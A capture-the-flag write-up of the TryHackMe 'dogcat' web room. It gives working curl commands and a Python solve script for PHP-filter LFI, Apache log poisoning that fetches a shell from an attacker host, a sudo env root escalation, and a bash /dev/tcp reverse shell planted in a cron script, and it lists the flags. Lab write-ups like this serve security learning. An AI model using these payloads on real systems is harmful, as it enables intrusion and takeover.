# dogcat

> **Solved by:** C4PT41N.4M3R1C4.exe (SAI ABHISHITH GUDLA)  
> **Team name:** AV3NG3RS.exe  
> **Site:** [av3ng3rs-exe.vercel.app](https://av3ng3rs-exe.vercel.app/)

## Challenge Overview

|Field|Details|
|-|-|
|CTF / Event|TryHackMe|
|Category|Web|
|Difficulty|Medium|
|Points|0|
|Date solved|2026-12-19|

**Description:**

> I made this website for viewing cat and dog images with . If you're feeling down, come look at some dogs/cats!

**Provided files / links:**

* **Target IP:** 10.49.131.125

**Hints given:** None

---

## Tools Used

* `nmap`: Port scanning and service enumeration
* `curl`: Web requests and PHP filter exploitation
* `base64`: Decoding PHP filter output
* `nc` (netcat): Reverse shell listener
* `python3 -m http.server`: Serving reverse shell payload
* `sudo`: Privilege escalation via GTFOBins
* `GTFOBins`: Reference for `env` binary exploitation

---

## Initial Analysis

**Command / script:**

```bash
sudo nano /etc/hosts  # Added: 10.49.131.125 dogcat.thm
nmap -sC -sV dogcat.thm -oN nmap_scan.txt
```

**Output:**

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
80/tcp open  http    Apache httpd 2.4.38 (Debian)
```

**Observation:** Two open ports — SSH (no creds) and HTTP. Web enumeration is the path forward.

---

## Step-by-Step Solution

### Step 1: Web enumeration & `view` parameter discovery

**What I did:** Visited `http://dogcat.thm`, inspected page source and network tab.

**Why:** Understand the application logic and find parameters.

**Command / script:**

```bash
curl http://dogcat.thm/ -o page.html
```

**Output:** Page with two buttons: "A dog" (`/?view=dog`) and "A cat" (`/?view=cat`).

**Clue that led to the next step:** The `view` parameter controls which image is shown. Testing `dog'` triggered a PHP include error.

---

### Step 3: PHP filter LFI & source code disclosure

**What I did:** Tested `view` parameter with `dog'` → PHP error showing `include()` in `/var/www/html/index.php:24`. Used PHP filter wrapper to read source files.

**Why:** The error revealed LFI via `include()`. PHP filters allow reading source code instead of executing it.

**Command / script:**

```bash
# Trigger error to confirm LFI
curl "http://dogcat.thm/?view=dog'" -o error.html

# Read source via base64 filter
curl "http://dogcat.thm/?view=php://filter/convert.base64-encode/resource=dog" -o dog.php
curl "http://dogcat.thm/?view=php://filter/convert.base64-encode/resource=cat" -o cat.php
curl "http://dogcat.thm/?view=php://filter/convert.base64-encode/resource=cat/../index" -o index.php

# Decode
base64 -d dog.php > dog_decoded.php
base64 -d cat.php > cat_decoded.php
base64 -d index.php > index_decoded.php
```

**Output:** Decoded source reveals:
- `index.php`: Includes `$_GET['view'] . $ext` where `$ext` defaults to `.php` but is controllable via `ext` parameter
- `dog.php` / `cat.php`: Simple image tags with PHP `rand()`

**Clue that led to the next step:** The `ext` parameter allows controlling file extension. Combined with `view`, we can include arbitrary files. Apache access logs are readable via LFI and contain User-Agent — log poisoning is possible.

---

### Step 4: Apache log poisoning → reverse shell

**What I did:** Injected PHP code into User-Agent header, which gets written to Apache access log. Then included the log via LFI to execute the payload and download a reverse shell.

**Why:** The `view` parameter with `ext=` allows including `/var/log/apache2/access.log`. User-Agent is reflected in logs.

**Command / script:**

```bash
# Prepare reverse shell (Pentest Monkey)
# Edit shell.php with attacker IP: 192.168.131.1, port 4444
python3 -m http.server 4445  # Serve shell.php

# Poison log via User-Agent
curl -A "<?php file_put_contents('shell.php', file_get_contents('http://192.168.131.1:4445/shell.php')); ?>" \
  "http://dogcat.thm/?view=/dog/../../../../var/log/apache2/access.log&ext="

# Trigger shell execution
curl "http://dogcat.thm/shell.php"

# Catch shell
nc -lvnp 4444
```

**Output:** Reverse shell as `www-data`.

**Clue that led to the next step:** Got shell and found two flags in `/var/www/html/flag.php` and `/var/www/flag2_QMW7JvaY2LvK.txt`.

---

### Step 5: Flag 1 & Flag 2

**What I did:** Read flags from web directory.

**Command / script:**

```bash
cat /var/www/html/flag.php
cat /var/www/flag2_QMW7JvaY2LvK.txt
```

**Output:**

```text
THM{Th1s_1s_N0t_4_Catdog_ab67edfa}
THM{LF1_t0_RC3_aec3fb}
```

**Clue that led to the next step:** Check `sudo -l` for privilege escalation.

---

### Step 6: Privilege escalation via `sudo env` (GTFOBins)

**What I did:** Ran `sudo -l` → found `(root) NOPASSWD: /usr/bin/env`. Used GTFOBins to spawn root shell.

**Why:** `env` allows running arbitrary commands as root when permitted via sudo.

**Command / script:**

```bash
sudo -l
sudo env /bin/sh
```

**Output:** Root shell in container (hostname `38c27ab9f438`).

**Clue that led to the next step:** Check `/root` for flag 3.

---

### Step 7: Flag 3 (container root)

**What I did:** Read flag in `/root`.

**Command / script:**

```bash
cat /root/flag3.txt
```

**Output:**

```text
THM{D1ff3r3r3nt_3nv1ronments_874112}
```

**Clue that led to the next step:** Hostname is alphanumeric → likely a container. Check `/opt` for escape vectors.

---

### Step 8: Container escape via cron job

**What I did:** Explored `/opt/backups/` → found `backup.sh` and `backup.tar`. Cron job runs `backup.sh` as root on host. Appended reverse shell to `backup.sh` and waited for cron execution.

**Why:** The backup script runs on the host via cron, providing host root execution.

**Command / script:**

```bash
cd /opt/backups
ls
# backup.sh  backup.tar

# Overwrite backup.sh with reverse shell
printf '#!/bin/bash\nbash -i >& /dev/tcp/192.168.131.1/4444 0>&1' > backup.sh

# Wait for cron (or trigger manually if possible)
# Catch shell on attacker machine
nc -lvnp 4444
```

**Output:** Root shell on host (hostname `dogcat`).

**Clue that led to the next step:** Read final flag in `/root/flag4.txt`.

---

### Step 9: Flag 4 (host root)

**What I did:** Read flag from host root directory.

**Command / script:**

```bash
cat /root/flag4.txt
```

**Output:**

```text
THM{esc4l4tions_on_esc4l4tions_on_esc4l4tions_7a52b17dba6ebb0dc38bc1049bcba02d}
```

---

## Dead Ends

|What I tried|Result|Why it failed|
|-|-|-|
|SSH brute force|No creds|No username/password list, not the intended path|
|Direct LFI to `/etc/passwd`|Blocked/failed|`ext` parameter defaults to `.php`, path traversal needs `ext=`|
|Other log files|Not accessible|Only Apache access log had controllable User-Agent|

---

## Solve Script

Saved at `Solve/dogcat_solve.py`.

```python
#!/usr/bin/env python3
"""
Dogcat THM - Automated solve script
Requires: target in /etc/hosts, attacker IP reachable
"""
import requests
import base64
import subprocess
import sys

TARGET = "http://dogcat.thm"
ATTACKER_IP = "192.168.131.1"
SHELL_PORT = 4444
HTTP_PORT = 4445

def php_filter_read(resource):
    """Read file via PHP base64 filter"""
    url = f"{TARGET}/?view=php://filter/convert.base64-encode/resource={resource}"
    r = requests.get(url)
    # Extract base64 from HTML
    import re
    match = re.search(r'Here you go!(.+?)<', r.text, re.DOTALL)
    if match:
        b64 = match.group(1).strip()
        return base64.b64decode(b64).decode()
    return None

def poison_log():
    """Inject PHP shell download via User-Agent"""
    payload = f"<?php file_put_contents('shell.php', file_get_contents('http://{ATTACKER_IP}:{HTTP_PORT}/shell.php')); ?>"
    headers = {"User-Agent": payload}
    url = f"{TARGET}/?view=/dog/../../../../var/log/apache2/access.log&ext="
    requests.get(url, headers=headers)

def main():
    print("[*] Reading source via PHP filter...")
    index_src = php_filter_read("cat/../index")
    print(index_src[:500])
    
    print("[*] Starting HTTP server for shell...")
    # python3 -m http.server 4445 in background
    
    print("[*] Poisoning Apache log...")
    poison_log()
    
    print("[*] Triggering shell download...")
    requests.get(f"{TARGET}/shell.php")
    
    print("[*] Catch shell with: nc -lvnp 4444")
    print("[*] Then: sudo env /bin/sh")
    print("[*] Then: echo 'bash -i >& /dev/tcp/192.168.131.1/4444 0>&1' > /opt/backups/backup.sh")
    print("[*] Catch host root shell on another nc listener")

if __name__ == "__main__":
    main()
```

---

## Key Takeaways

* **PHP filter wrapper LFI**: `php://filter/convert.base64-encode/resource=...` reads source code instead of executing it
* **Apache log poisoning**: User-Agent (and other headers) reflected in access logs → LFI to log file = RCE
* **Controllable `ext` parameter**: Allows removing `.php` extension to include arbitrary files (logs, etc.)
* **GTFOBins `env`**: `sudo env /bin/sh` spawns root shell when `env` is permitted
* **Container detection**: Alphanumeric hostname (`38c27ab9f438`) indicates container; host escape via cron on shared filesystem
* **Cron job escape**: Writable script in `/opt/backups/backup.sh` executed by host cron → host root

---

## Flag

```text
THM{Th1s_1s_N0t_4_Catdog_ab67edfa}
THM{LF1_t0_RC3_aec3fb}
THM{D1ff3r3r3nt_3nv1ronments_874112}
THM{esc4l4tions_on_esc4l4tions_on_esc4l4tions_7a52b17dba6ebb0dc38bc1049bcba02d}
```